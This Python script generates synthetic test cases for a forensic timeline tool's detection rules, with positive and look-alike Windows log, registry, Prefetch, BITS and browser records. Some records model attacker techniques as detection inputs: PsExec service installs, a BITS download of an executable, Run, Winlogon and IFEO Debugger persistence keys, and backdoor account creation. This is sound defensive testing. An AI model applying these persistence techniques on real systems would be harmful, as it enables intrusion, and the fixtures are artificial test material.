"""Generate tests/fixtures/pivots/cases.jsonl: synthetic timeline events for the pivot rules.

usage: python3 -I tests/fixtures/pivots/make_cases.py > tests/fixtures/pivots/cases.jsonl

Each case is one timeline event line (the shape `forensicat timeline` writes) with the
exact set of rule IDs it must match ("expect") and, for look-alikes, the rules
it resembles but must not match ("lookalike_of") and why. Every rule needs at
least one positive case and one look-alike; tests/pivots.rs (Rust) and
tools/verify_pivots.py --cases (Python) both enforce that and evaluate every case.

Values are modelled on Microsoft's documented EventData names (see docs/pivots.md)
and on records seen in the pinned public samples. They are synthetic: no case is
copied from a real log.
"""
import json

SEC = ("Microsoft-Windows-Security-Auditing", "Security")
SYSMON = ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational")
SCM = ("Service Control Manager", "System")
TS = ("Microsoft-Windows-TaskScheduler", "Microsoft-Windows-TaskScheduler/Operational")
RCM = ("Microsoft-Windows-TerminalServices-RemoteConnectionManager",
       "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational")
LSM = ("Microsoft-Windows-TerminalServices-LocalSessionManager",
       "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational")
PS = ("Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational")
PSCORE = ("PowerShellCore", "PowerShellCore/Operational")
PSCLASSIC = ("PowerShell", "Windows PowerShell")
WINRM = ("Microsoft-Windows-WinRM", "Microsoft-Windows-WinRM/Operational")
WMI = ("Microsoft-Windows-WMI-Activity", "Microsoft-Windows-WMI-Activity/Operational")
BITS = ("Microsoft-Windows-Bits-Client", "Microsoft-Windows-Bits-Client/Operational")
APP_EVENTSYSTEM = ("Microsoft-Windows-EventSystem", "Application")
WINLOGON_APP = ("Microsoft-Windows-Winlogon", "Application")

TIME = {"status": "valid", "value": "2026-01-02T03:04:05.1234567Z", "filetime": 134117390451234567,
        "field": "System/TimeCreated/@SystemTime"}
N = [0]


def evtx(src, eid, named=None, userdata=None, unnamed=None):
    """A timeline event line for an EVTX record."""
    N[0] += 1
    provider, channel = src
    payload = []
    for k, v in (named or []):
        payload.append({"path": "EventData/Data", "name": k, "value": v})
    for k, v in (userdata or []):
        payload.append({"path": "UserData/EventXML/" + k, "name": None, "value": v})
    for v in (unnamed or []):
        payload.append({"path": "EventData/Data", "name": None, "value": v})
    return {
        "forensicat_schema": "forensicat.timeline.event/1", "time": TIME, "written_time": TIME,
        "source": {"source_id": "forensicat-src-00000000000000%02x" % (N[0] % 256), "relative_path": "synthetic/case.evtx",
                   "evidence_instance": "synthetic", "artifact": "evtx"},
        "locator": {"chunk_number": 0, "file_offset": 4096 + 512 * N[0], "record_number": N[0]},
        "event": {"provider": provider, "channel": channel, "event_id": str(eid), "event_record_id": str(N[0]),
                  "computer": "HOST1.example.test", "payload": payload, "elements": []},
    }


def mft(path):
    N[0] += 1
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": TIME,
            "source": {"source_id": "forensicat-src-mft", "relative_path": "C/$MFT", "evidence_instance": "synthetic", "artifact": "mft"},
            "locator": {"file_offset": 1024 * N[0], "mft_entry": N[0], "mft_sequence": 1},
            "event": {"attribute": "$FILE_NAME", "macb": "MACB", "path": path, "path_status": "resolved", "in_use": True}}


def usn(path, reasons=("FILE_CREATE",)):
    N[0] += 1
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": TIME,
            "source": {"source_id": "forensicat-src-usn", "relative_path": "C/$Extend/$J", "evidence_instance": "synthetic", "artifact": "usn"},
            "locator": {"file_offset": 8 * N[0], "usn": 8 * N[0]},
            "usn": {"reasons": list(reasons), "file_name": path.split("\\")[-1],
                    "path": {"status": "resolved", "full_path": path, "parent_path": path.rsplit("\\", 1)[0] or "\\"}}}


def hive(key_path, root="ROOT"):
    N[0] += 1
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "field": "key last write"},
            "source": {"source_id": "forensicat-src-hive", "relative_path": "C/Windows/System32/config/SOFTWARE",
                       "evidence_instance": "synthetic", "artifact": "registry_hive"},
            "locator": {"file_offset": 4096 + 32 * N[0], "cell_offset": 32 * N[0], "image": "primary"},
            "registry": {"event_type": "key_last_write", "key_path": key_path, "key_name": key_path.split("\\")[-1],
                         "root_key_name": root, "hive_file_name": "\\SystemRoot\\System32\\Config\\SOFTWARE",
                         "subkey_count": 0, "value_count": 1, "flags": 32, "values": []}}


def value_event(event_type, key_path, parsed, value_name=None, hive_path="C/Windows/System32/config/SOFTWARE"):
    """A registry value-parser event (docs/registry-artifacts.md)."""
    e = hive(key_path)
    e["source"]["relative_path"] = hive_path
    r = e["registry"]
    e["registry"] = {"event_type": event_type, "key_path": key_path, "path_status": "valid",
                     "root_key_name": r["root_key_name"], "hive_file_name": r["hive_file_name"],
                     "key_last_write": {**TIME, "field": "key last-write time"}, "parsed": parsed}
    if value_name is not None:
        e["registry"]["value_name"] = value_name
    return e


def prefetch(kind="run", exe="PSEXESVC.EXE", slot=0):
    N[0] += 1
    body = {"kind": kind, "executable": exe, "prefetch_hash": "0x0A1B2C3D", "format_version": 30, "compressed": True,
            "run_count": 3, "run_times_recorded": 3}
    if kind == "run":
        body["run_slot"] = slot
    else:
        body["volume"] = {"device_path": "\\VOLUME{01d1217a9c4c6779-8c9f49ec}", "serial_number": "0x8C9F49EC", "directory_count": 4}
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "field": "Prefetch last run time [%d]" % slot},
            "source": {"source_id": "forensicat-src-pf", "relative_path": "C/Windows/Prefetch/%s-0A1B2C3D.pf" % exe,
                       "evidence_instance": "synthetic", "artifact": "prefetch"},
            "locator": {"scca_offset": 128 + 8 * slot, "item": N[0]}, "prefetch": body}


def lnk(rel, kind="target_times", path="C:\\Users\\bob\\AppData\\Local\\Temp\\u.exe"):
    N[0] += 1
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "field": "LNK header target times"},
            "source": {"source_id": "forensicat-src-lnk", "relative_path": rel, "evidence_instance": "synthetic", "artifact": "lnk"},
            "locator": {"file_offset": 0, "item": N[0]},
            "lnk": {"kind": kind, "local_path": path, "arguments": "-q", "macb": "MA.B", "times": ["accessed", "created", "modified"]}}


def pca(kind="app_launch", path="C:\\Users\\bob\\Downloads\\tool.exe"):
    N[0] += 1
    body = {"kind": kind, "file": "PcaAppLaunchDic" if kind == "app_launch" else "PcaGeneralDb",
            "path": path, "time_text": "2026-01-02 03:04:05.123"}
    if kind == "general_db":
        body.update({"run_status": "2", "description": "tool", "vendor": "x", "version": "1.0",
                     "program_id": "0006", "exit_code": "Abnormal process exit with code 0x2"})
    rel = "C/Windows/appcompat/pca/" + ("PcaAppLaunchDic.txt" if kind == "app_launch" else "PcaGeneralDb0.txt")
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "raw": "2026-01-02 03:04:05.123", "field": "pca.last_launch"},
            "source": {"source_id": "forensicat-src-pca", "relative_path": rel, "evidence_instance": "synthetic", "artifact": "pca"},
            "locator": {"file_offset": 0, "line": N[0], "item": N[0]}, "pca": body}


def transcript(kind="command_start", prompts=("PS C:\\> whoami",)):
    N[0] += 1
    body = {"kind": kind, "session": 1, "username": "EXAMPLE\\alice", "runas_user": "EXAMPLE\\alice", "configuration_name": None,
            "machine": "WKS7 (Microsoft Windows NT 10.0.19045.0)",
            "host_application": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "process_id": "4242"}
    if kind != "transcript_end":
        body["output"] = {"lines": len(prompts), "first_line": 20, "last_line": 19 + len(prompts),
                          "prompt_lines_total": len(prompts), "prompt_lines": list(prompts)}
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "raw": "20260102030405", "field": "powershell_transcript.%s_time" % kind},
            "source": {"source_id": "forensicat-src-pst", "relative_path": "C/Users/alice/Documents/PowerShell_transcript.WKS7.x.20260102030405.txt",
                       "evidence_instance": "synthetic", "artifact": "powershell_transcript"},
            "locator": {"file_offset": 64, "line": N[0], "item": N[0]}, "powershell_transcript": body}


def fwlog(action="DROP", pid=None):
    N[0] += 1
    rec = {"date": "2026-01-02", "time": "03:04:05", "action": action, "protocol": "TCP", "src_ip": "198.51.100.7",
           "dst_ip": "10.0.0.7", "src_port": "50123", "dst_port": "445", "size": "52", "path": "RECEIVE"}
    if pid is not None:
        rec["pid"] = pid
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "raw": "2026-01-02 03:04:05", "field": "firewall.date_time"},
            "source": {"source_id": "forensicat-src-fw", "relative_path": "C/Windows/System32/LogFiles/Firewall/pfirewall.log",
                       "evidence_instance": "synthetic", "artifact": "firewall_log"},
            "locator": {"file_offset": 200, "line": N[0], "item": N[0]},
            "firewall_log": {"kind": "connection", "action": action, "record": rec, "time_format": "Local",
                             "fields_declared": True, "version": "1.5"}}


def browser(artifact, kind, body, rel, table, field):
    """A timeline event line for a browser SQLite row, shaped like Forensicat's output for the pinned samples."""
    N[0] += 1
    b = dict(body)
    b.update({"sqlite_view": "file", "kind": kind})
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "field": field},
            "source": {"source_id": "forensicat-src-br%02x" % (N[0] % 256), "relative_path": rel,
                       "evidence_instance": "synthetic", "artifact": artifact},
            "locator": {"table": table, "rowid": N[0], "view": "file", "item": N[0]}, artifact: b}


def srum(kind, event, columns, table, field):
    """A timeline event line for a SRUM provider table row, shaped like Forensicat's output for the pinned samples."""
    N[0] += 1
    b = {"kind": kind, "event": event, "table": table, "provider": "provider", "auto_inc_id": N[0],
         "recorded": {"utc": TIME["value"], "ole_date": 46024.12783564815}, "app_id": 418,
         "app": "\\Device\\HarddiskVolume3\\Users\\alice\\Downloads\\tool.exe", "app_id_type": 0,
         "user_id": 224, "user_sid": "S-1-5-21-1-2-3-1001", "user_profile_path": "C:\\Users\\alice", "user_name": "alice",
         "columns": dict(columns)}
    if "InterfaceLuid" in columns:
        b["interface_type"] = columns["InterfaceLuid"] >> 48
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "field": field},
            "source": {"source_id": "forensicat-src-sr%02x" % (N[0] % 256), "relative_path": "04_Execution/SRUDB.dat",
                       "evidence_instance": "synthetic", "artifact": "srum"},
            "locator": {"table": table, "row": N[0], "page": 40, "item": N[0]}, "srum": b}


def task(kind, fmt, **body):
    """A timeline event line for a scheduled task file, shaped like Forensicat's output for the pinned samples."""
    N[0] += 1
    b = {"kind": kind, "format": fmt, "uri": "\\Updater" if fmt == "xml" else None, "author": "HOST1\\alice",
         "commands": ["C:\\Users\\Public\\u.exe /q"], "run_as": ["S-1-5-18"] if fmt == "xml" else [], "enabled": True}
    b.update(body)
    loc = {"element": "RegistrationInfo/Date"} if fmt == "xml" else {"file_offset": 52}
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "field": "Task RegistrationInfo/Date"},
            "source": {"source_id": "forensicat-src-ta%02x" % (N[0] % 256),
                       "relative_path": "07_Persistence/Tasks/Updater" + ("" if fmt == "xml" else ".job"),
                       "evidence_instance": "synthetic", "artifact": "scheduled_task"},
            "locator": {**loc, "item": 0}, "scheduled_task": b}


def bits_queue(record, event, **body):
    """A timeline event line for a job or file of the BITS queue, shaped like Forensicat's output for the pinned samples."""
    N[0] += 1
    b = {"record": record, "event": event, "recovered": False, "job_id": "{266504AC-0000-0000-0000-000000000001}", "name": "Job"}
    if record == "job":
        b.update({"type": "download", "priority": "normal", "state": "transferred", "owner_sid": "S-1-5-21-1-2-3-1001",
                  "created_by": "C:\\Windows\\System32\\bitsadmin.exe", "has_notify_command": False, "notify_command": None,
                  "notify_arguments": None, "urls": ["http://198.51.100.7/u.exe"], "local_files": ["C:\\Users\\Public\\u.exe"]})
    else:
        b.update({"local_file": "C:\\Users\\Public\\u.exe", "remote_url": "http://198.51.100.7/u.exe"})
    b.update(body)
    return {"forensicat_schema": "forensicat.timeline.event/1", "time": {**TIME, "field": "BITS job creation time"},
            "source": {"source_id": "forensicat-src-bi%02x" % (N[0] % 256), "relative_path": "07_Persistence/BITS_qmgr/qmgr.db",
                       "evidence_instance": "synthetic", "artifact": "bits"},
            "locator": {"table": "Jobs", "row": N[0], "page": 31, "item": N[0]}, "bits": b}


SRUM_NET = "{973F5D5C-1D90-4944-BE8E-24B94231A174}"
SRUM_CONN = "{DD6636C4-8929-4683-974E-22C046A43763}"
SRUM_APP = "{D10CA2FE-6FCF-4F6D-848E-B2E99266FA89}"
SRUM_LUID = 1689399632855040  # IfType 6 (Ethernet) in bits 48 to 63


CHROME_DL = {"record": "download", "id": 1, "guid": "00000000-0000-4000-8000-000000000001",
             "current_path": "C:\\Users\\alice\\Downloads\\tool.exe", "target_path": "C:\\Users\\alice\\Downloads\\tool.exe",
             "start_time": 13410000000000000, "end_time": 13410000005000000, "received_bytes": 1024, "total_bytes": 1024,
             "state": 1, "danger_type": 0, "interrupt_reason": 0, "opened": 0, "referrer": "https://example.test/",
             "tab_url": "https://example.test/get", "mime_type": "application/octet-stream",
             "url_chain": ["https://example.test/get", "https://198.51.100.7/tool.exe"],
             "state_name": "COMPLETE", "danger_type_name": "NOT_DANGEROUS", "interrupt_reason_name": "NONE",
             "profile": {"user": "alice", "browser": "Chrome", "profile": "Default"}}
CHROME_REL = "06_Browser/alice/Chrome/Default/History"
FF_DL = {"record": "download", "id": 1, "place_id": 3, "url": "https://198.51.100.7/tool.exe", "title": "tool.exe",
         "destination_uri": "file:///C:/Users/alice/Downloads/tool.exe", "dateAdded": 1767323045123456, "lastModified": 1767323045123456,
         "metadata": {"state": 1, "endTime": 1767323050000, "fileSize": 1024}, "metadata_end_time": 1767323050000,
         "metadata_state_name": "FINISHED", "profile": {"user": "alice", "browser": "Firefox", "profile": "x1y2z3.default-release"}}
FF_REL = "06_Browser/alice/Firefox/x1y2z3.default-release/places.sqlite"
FF_LEGACY = {"record": "download", "id": 1, "name": "tool.exe", "source": "http://198.51.100.7/tool.exe",
             "target": "file:///C:/Users/alice/Downloads/tool.exe", "startTime": 1374173999312000, "endTime": 1374174078578000,
             "state": 1, "referrer": None, "currBytes": 1024, "maxBytes": 1024, "mimeType": "application/octet-stream"}
FF_LEGACY_REL = "06_Browser/alice/Firefox/old.default/downloads.sqlite"


CASES = []


def case(name, event, expect, lookalike_of=(), why=""):
    CASES.append({"name": name, "expect": sorted(expect), "lookalike_of": sorted(lookalike_of), "why": why, "event": event})


LOGON = [("TargetUserName", "alice"), ("TargetDomainName", "EXAMPLE"), ("TargetLogonId", "0x3e7a1"),
         ("LogonProcessName", "NtLmSsp "), ("AuthenticationPackageName", "NTLM"), ("WorkstationName", "WKS7"),
         ("IpAddress", "10.0.0.7"), ("IpPort", "49812")]

# ---------------- execution ----------------
P4688 = [("SubjectUserName", "alice"), ("SubjectDomainName", "EXAMPLE"), ("NewProcessName", "C:\\Windows\\System32\\notepad.exe"),
         ("TokenElevationType", "%%1938"), ("CommandLine", "notepad.exe a.txt"), ("ParentProcessName", "C:\\Windows\\explorer.exe")]
case("4688 notepad from explorer", evtx(SEC, 4688, P4688), ["execution.process_created_security"])
case("4689 process exit is not creation", evtx(SEC, 4689, [("ProcessName", "C:\\Windows\\System32\\notepad.exe")]), [],
     ["execution.process_created_security"], "same log, different event ID")
case("4688 from another provider in Application", evtx(("Contoso App", "Application"), 4688, [("x", "y")]), [],
     ["execution.process_created_security", "powershell.process_created_security"], "event ID reused by another provider")
S1 = [("Image", "C:\\Windows\\System32\\whoami.exe"), ("CommandLine", "whoami /all"), ("ParentImage", "C:\\Windows\\System32\\cmd.exe"),
      ("ParentCommandLine", "cmd.exe"), ("User", "EXAMPLE\\alice"), ("Hashes", "SHA256=00")]
case("Sysmon 1 whoami from cmd", evtx(SYSMON, 1, S1), ["execution.process_created_sysmon"])
case("Sysmon 5 process terminated", evtx(SYSMON, 5, [("Image", "C:\\Windows\\System32\\whoami.exe")]), [],
     ["execution.process_created_sysmon"], "Sysmon 5 is process terminated")
case("event 1 from Kernel-General in System", evtx(("Microsoft-Windows-Kernel-General", "System"), 1, [("NewTime", "x")]), [],
     ["execution.process_created_sysmon"], "event ID 1 of another provider (seen in the pinned system.evtx)")
case("TaskScheduler 200 action started", evtx(TS, 200, [("TaskName", "\\Updater"), ("ActionName", "C:\\u.exe"), ("TaskInstanceId", "{1}")]),
     ["execution.scheduled_task_action"])
case("TaskScheduler 201 action completed", evtx(TS, 201, [("TaskName", "\\Updater"), ("ResultCode", "0")]), ["execution.scheduled_task_action"])
case("TaskScheduler 102 task finished", evtx(TS, 102, [("TaskName", "\\Updater")]), [],
     ["execution.scheduled_task_action"], "other TaskScheduler event")
case("event 200 in System from another provider", evtx(("Microsoft-Windows-Kernel-Power", "System"), 200, []), [],
     ["execution.scheduled_task_action"])
case("Prefetch file in $MFT", mft("\\Windows\\Prefetch\\CMD.EXE-0BD30981.pf"), ["execution.prefetch_file_mft"])
case("Prefetch 8.3 name, upper case", mft("\\WINDOWS\\Prefetch\\SVCHOS~1.PF"), ["execution.prefetch_file_mft"])
case("Layout.ini in Prefetch", mft("\\Windows\\Prefetch\\Layout.ini"), [], ["execution.prefetch_file_mft"], "not a .pf file")
case(".pf outside the Prefetch directory", mft("\\Users\\bob\\Windows\\Prefetch\\CMD.EXE-0BD30981.pf"), [],
     ["execution.prefetch_file_mft"], "path must start at the volume's \\Windows\\Prefetch\\")
case("Prefetch directory itself", mft("\\Windows\\Prefetch"), [], ["execution.prefetch_file_mft"])
case("Prefetch file in USN", usn("\\Windows\\Prefetch\\EVIL.EXE-12345678.pf", ["FILE_CREATE", "DATA_EXTEND"]), ["execution.prefetch_file_usn"])
case("USN .pf elsewhere", usn("\\Temp\\EVIL.EXE-12345678.pf"), [], ["execution.prefetch_file_usn"])
case("Prefetch file in a registry key name", hive("Software\\Windows\\Prefetch\\A.pf"), [],
     ["execution.prefetch_file_mft", "execution.prefetch_file_usn"], "registry events are not file-system events")
BAM = "ControlSet001\\Services\\bam\\State\\UserSettings\\S-1-5-21-1-2-3-1001"
case("BAM entry", value_event("bam_entry", BAM, {"service": "bam", "control_set": 1, "sid": "S-1-5-21-1-2-3-1001",
                                                  "path": "\\Device\\HarddiskVolume2\\Users\\bob\\x.exe"},
                              "\\Device\\HarddiskVolume2\\Users\\bob\\x.exe", "C/Windows/System32/config/SYSTEM"),
     ["execution.bam_registry"])
case("BAM key's own last-write", hive(BAM), [], ["execution.bam_registry"], "the key event is not a BAM entry")
UA = "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist\\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\\Count"
case("UserAssist entry", value_event("userassist_entry", UA, {"guid": "{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}", "format_version": 5,
                                                              "name": "{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\\cmd.exe", "run_count": 3},
                                     "{1NP14R77-02R7-4R5Q-O744-2RO1NR5198O7}\\pzq.rkr", "Users/bob/NTUSER.DAT"),
     ["execution.userassist_registry"])
case("UserAssist counter value", value_event("userassist_entry", UA, {"format_version": 5, "name": "UEME_CTLCUACount:ctor", "run_count": 0},
                                             "HRZR_PGYPHNPbhag:pgbe", "Users/bob/NTUSER.DAT"), [],
     ["execution.userassist_registry"], "UEME_CTL values are Explorer's own counters, not programs")
case("ShimCache entry", value_event("appcompatcache_entry", "ControlSet001\\Control\\Session Manager\\AppCompatCache",
                                    {"format": "10_creators_update", "path": "C:\\x.exe"}, "AppCompatCache",
                                    "C/Windows/System32/config/SYSTEM"), [],
     ["execution.bam_registry", "execution.userassist_registry"], "a ShimCache entry is not on its own evidence that the file ran")

case("Prefetch last run", prefetch(), ["execution.prefetch_run"])
case("Prefetch earlier run (slot 7)", prefetch(slot=7), ["execution.prefetch_run"])
case("Prefetch volume creation time", prefetch(kind="volume_created"), [], ["execution.prefetch_run"],
     "when the volume was formatted, not when the program ran")

case("PCA launch dictionary entry", pca(), ["execution.pca_app_launch"])
case("PCA general database line (an application exit)", pca(kind="general_db"), [], ["execution.pca_app_launch"],
     "PcaGeneralDb lines are compatibility errors and exits; no public source gives their columns")
case("$MFT record of PcaAppLaunchDic.txt", mft("\\Windows\\appcompat\\pca\\PcaAppLaunchDic.txt"), [], ["execution.pca_app_launch"],
     "the file's own $MFT record is not a launch")

# ---------------- logon ----------------
case("4624 interactive", evtx(SEC, 4624, LOGON + [("LogonType", "2")]), ["logon.success"])
case("4624 network", evtx(SEC, 4624, LOGON + [("LogonType", "3")]), ["logon.success", "lateral_movement.network_logon"])
case("4624 remote interactive", evtx(SEC, 4624, LOGON + [("LogonType", "10")]), ["logon.success", "lateral_movement.rdp_logon"])
case("4624 service logon", evtx(SEC, 4624, LOGON + [("LogonType", "5")]), ["logon.success"],
     ["lateral_movement.network_logon", "lateral_movement.rdp_logon"], "LogonType 5 is neither 3 nor 10")
case("4624 LogonType 30", evtx(SEC, 4624, LOGON + [("LogonType", "30")]), ["logon.success"],
     ["lateral_movement.network_logon"], "equals, not prefix: 30 is not 3")
case("4624 LogonType 100", evtx(SEC, 4624, LOGON + [("LogonType", "100")]), ["logon.success"],
     ["lateral_movement.rdp_logon"], "equals, not prefix: 100 is not 10")
case("4624 without LogonType", evtx(SEC, 4624, LOGON), ["logon.success"],
     ["lateral_movement.network_logon", "lateral_movement.rdp_logon"], "a missing field never satisfies equals")
case("4625 failed network logon", evtx(SEC, 4625, LOGON + [("LogonType", "3"), ("Status", "0xc000006d"), ("SubStatus", "0xc000006a")]),
     ["logon.failure"], ["lateral_movement.network_logon"], "failed logon is not a network logon")
case("Application 4625 from EventSystem", evtx(APP_EVENTSYSTEM, 4625, unnamed=["x"]), [], ["logon.failure"],
     "same ID in the Application log (seen in the pinned Application.evtx)")
case("4648 explicit credentials", evtx(SEC, 4648, [("SubjectUserName", "alice"), ("TargetUserName", "admin"), ("TargetServerName", "SRV1"),
                                                   ("ProcessName", "C:\\Windows\\System32\\svchost.exe"), ("IpAddress", "10.0.0.9")]),
     ["logon.explicit_credentials", "lateral_movement.explicit_credentials"])
case("4648 in ForwardedEvents keeps channel Security", evtx(SEC, 4648, [("TargetUserName", "x")]),
     ["logon.explicit_credentials", "lateral_movement.explicit_credentials"])
case("4648 from a non-Security channel", evtx(("Microsoft-Windows-Security-Auditing", "ForwardedEvents"), 4648, [("TargetUserName", "x")]), [],
     ["logon.explicit_credentials", "lateral_movement.explicit_credentials"], "channel must be Security")
case("4672 special privileges", evtx(SEC, 4672, [("SubjectUserName", "admin"), ("PrivilegeList", "SeDebugPrivilege")]), ["logon.special_privileges"])
case("4673 privileged service called", evtx(SEC, 4673, [("SubjectUserName", "admin")]), [], ["logon.special_privileges"])
case("4634 logoff", evtx(SEC, 4634, [("TargetUserName", "alice"), ("LogonType", "3")]), ["logon.logoff"])
case("4647 user logoff", evtx(SEC, 4647, [("TargetUserName", "alice")]), ["logon.logoff"])
case("4635 does not exist as logoff", evtx(SEC, 4635, []), [], ["logon.logoff"])
case("4768 TGT", evtx(SEC, 4768, [("TargetUserName", "alice"), ("IpAddress", "::ffff:10.0.0.7"), ("Status", "0x0")]), ["logon.kerberos_tgt"])
case("4771 pre-auth failed is not 4768", evtx(SEC, 4771, [("TargetUserName", "alice")]), [], ["logon.kerberos_tgt"])
case("4769 service ticket", evtx(SEC, 4769, [("TargetUserName", "alice@EXAMPLE"), ("ServiceName", "cifs/srv1")]), ["logon.kerberos_service_ticket"])
case("4770 ticket renewed", evtx(SEC, 4770, [("TargetUserName", "alice")]), [], ["logon.kerberos_service_ticket"])
case("4776 NTLM validation", evtx(SEC, 4776, [("PackageName", "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0"), ("TargetUserName", "bob"),
                                              ("Workstation", "WKS9"), ("Status", "0x0")]), ["logon.ntlm_validation"])
case("4776 with lower-case channel and provider", evtx(("microsoft-windows-security-auditing", "security"), 4776, [("TargetUserName", "bob")]),
     ["logon.ntlm_validation"], why="provider and channel compare ASCII case-insensitively")
case("4777 validation failed on DC (different ID)", evtx(SEC, 4777, []), [], ["logon.ntlm_validation"])
case("4778 reconnect", evtx(SEC, 4778, [("AccountName", "alice"), ("SessionName", "RDP-Tcp#3"), ("ClientName", "LAPTOP"), ("ClientAddress", "10.0.0.5")]),
     ["logon.session_reconnect_disconnect"])
case("4779 disconnect", evtx(SEC, 4779, [("AccountName", "alice")]), ["logon.session_reconnect_disconnect"])
case("4800 workstation locked", evtx(SEC, 4800, [("TargetUserName", "alice")]), [], ["logon.session_reconnect_disconnect"])
case("4778 from the TerminalServices log", evtx(LSM, 4778, []), [], ["logon.session_reconnect_disconnect"], "channel must be Security")
case("Security record with no provider", evtx(("", "Security"), 4624, LOGON + [("LogonType", "3")]), [],
     ["logon.success", "lateral_movement.network_logon"], "a record without a provider is never a candidate")

# ---------------- persistence ----------------
SVC7045 = [("ServiceName", "PSEXESVC"), ("ImagePath", "%SystemRoot%\\PSEXESVC.exe"), ("ServiceType", "user mode service"),
           ("StartType", "demand start"), ("AccountName", "LocalSystem")]
case("7045 PSEXESVC installed", evtx(SCM, 7045, SVC7045), ["persistence.service_installed_system", "lateral_movement.service_installed"])
case("7036 service state change", evtx(SCM, 7036, unnamed=["PSEXESVC", "running"]), [],
     ["persistence.service_installed_system", "lateral_movement.service_installed"], "state change, not installation")
case("7045 from another provider", evtx(("Contoso Updater", "System"), 7045, [("ServiceName", "x")]), [],
     ["persistence.service_installed_system", "lateral_movement.service_installed"])
case("4697 service installed", evtx(SEC, 4697, [("ServiceName", "evil"), ("ServiceFileName", "C:\\evil.exe"), ("ServiceAccount", "LocalSystem")]),
     ["persistence.service_installed_security"])
case("4697 in System log", evtx(("Microsoft-Windows-Security-Auditing", "System"), 4697, [("ServiceName", "x")]), [],
     ["persistence.service_installed_security"])
case("4698 task created", evtx(SEC, 4698, [("SubjectUserName", "admin"), ("TaskName", "\\Upd"), ("TaskContent", "<Task/>")]),
     ["persistence.scheduled_task_created_security"])
case("4702 task updated", evtx(SEC, 4702, [("TaskName", "\\Upd"), ("TaskContentNew", "<Task/>")]), ["persistence.scheduled_task_created_security"])
case("4699 task deleted", evtx(SEC, 4699, [("TaskName", "\\Upd")]), [], ["persistence.scheduled_task_created_security"], "deletion")
case("TaskScheduler 106 registered", evtx(TS, 106, [("TaskName", "\\At1"), ("UserContext", "EXAMPLE\\admin")]),
     ["persistence.scheduled_task_registered", "lateral_movement.scheduled_task_registered"])
case("TaskScheduler 141 deleted", evtx(TS, 141, [("TaskName", "\\At1")]), [],
     ["persistence.scheduled_task_registered", "lateral_movement.scheduled_task_registered"])
case("106 in System from another provider", evtx(("Microsoft-Windows-Kernel-Boot", "System"), 106, []), [],
     ["persistence.scheduled_task_registered"])
case("4720 account created", evtx(SEC, 4720, [("TargetUserName", "support$"), ("TargetSid", "S-1-5-21-1-1001")]), ["persistence.account_created"])
case("4722 account enabled", evtx(SEC, 4722, [("TargetUserName", "support$")]), [], ["persistence.account_created"])
case("4732 added to local group", evtx(SEC, 4732, [("MemberSid", "S-1-5-21-1-1001"), ("TargetUserName", "Administrators")]),
     ["persistence.group_member_added"])
case("4728 added to global group", evtx(SEC, 4728, [("MemberName", "CN=x"), ("TargetUserName", "Domain Admins")]), ["persistence.group_member_added"])
case("4756 added to universal group", evtx(SEC, 4756, [("MemberName", "CN=x"), ("TargetUserName", "Enterprise Admins")]),
     ["persistence.group_member_added"])
case("4733 removed from local group", evtx(SEC, 4733, [("TargetUserName", "Administrators")]), [], ["persistence.group_member_added"])
case("Sysmon 19 WMI filter", evtx(SYSMON, 19, [("EventType", "WmiFilterEvent"), ("Operation", "Created"), ("Name", "f"), ("Query", "SELECT")]),
     ["persistence.wmi_subscription_sysmon"])
case("Sysmon 20 WMI consumer", evtx(SYSMON, 20, [("EventType", "WmiConsumerEvent"), ("Type", "Command Line"), ("Destination", "cmd")]),
     ["persistence.wmi_subscription_sysmon"])
case("Sysmon 21 WMI binding", evtx(SYSMON, 21, [("Consumer", "c"), ("Filter", "f")]), ["persistence.wmi_subscription_sysmon"])
case("Sysmon 18 pipe connected", evtx(SYSMON, 18, [("PipeName", "\\x")]), [], ["persistence.wmi_subscription_sysmon"])
case("WMI-Activity 5861", evtx(WMI, 5861, userdata=[("Namespace", "//./root/subscription"), ("ESS", "f"), ("CONSUMER", "c")]),
     ["persistence.wmi_subscription_wmi_activity"])
case("WMI-Activity 5857 provider started", evtx(WMI, 5857, userdata=[("ProviderName", "x")]), [], ["persistence.wmi_subscription_wmi_activity"])
RUN = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"
case("Sysmon 13 Run value set", evtx(SYSMON, 13, [("EventType", "SetValue"), ("TargetObject", RUN), ("Details", "C:\\u.exe")]),
     ["persistence.autostart_registry_sysmon"])
case("Sysmon 12 RunOnce key created (lower case)", evtx(SYSMON, 12, [("EventType", "CreateKey"),
     ("TargetObject", "hku\\s-1-5-21\\software\\microsoft\\windows\\currentversion\\runonce")]), ["persistence.autostart_registry_sysmon"])
case("Sysmon 13 Wow6432Node Run", evtx(SYSMON, 13, [("TargetObject", "HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run\\x")]),
     ["persistence.autostart_registry_sysmon"])
case("Sysmon 13 Winlogon Userinit", evtx(SYSMON, 13, [("TargetObject", "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Userinit")]),
     ["persistence.autostart_registry_sysmon"])
case("Sysmon 13 IFEO Debugger", evtx(SYSMON, 13, [("TargetObject",
     "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\\Debugger")]),
     ["persistence.autostart_registry_sysmon"])
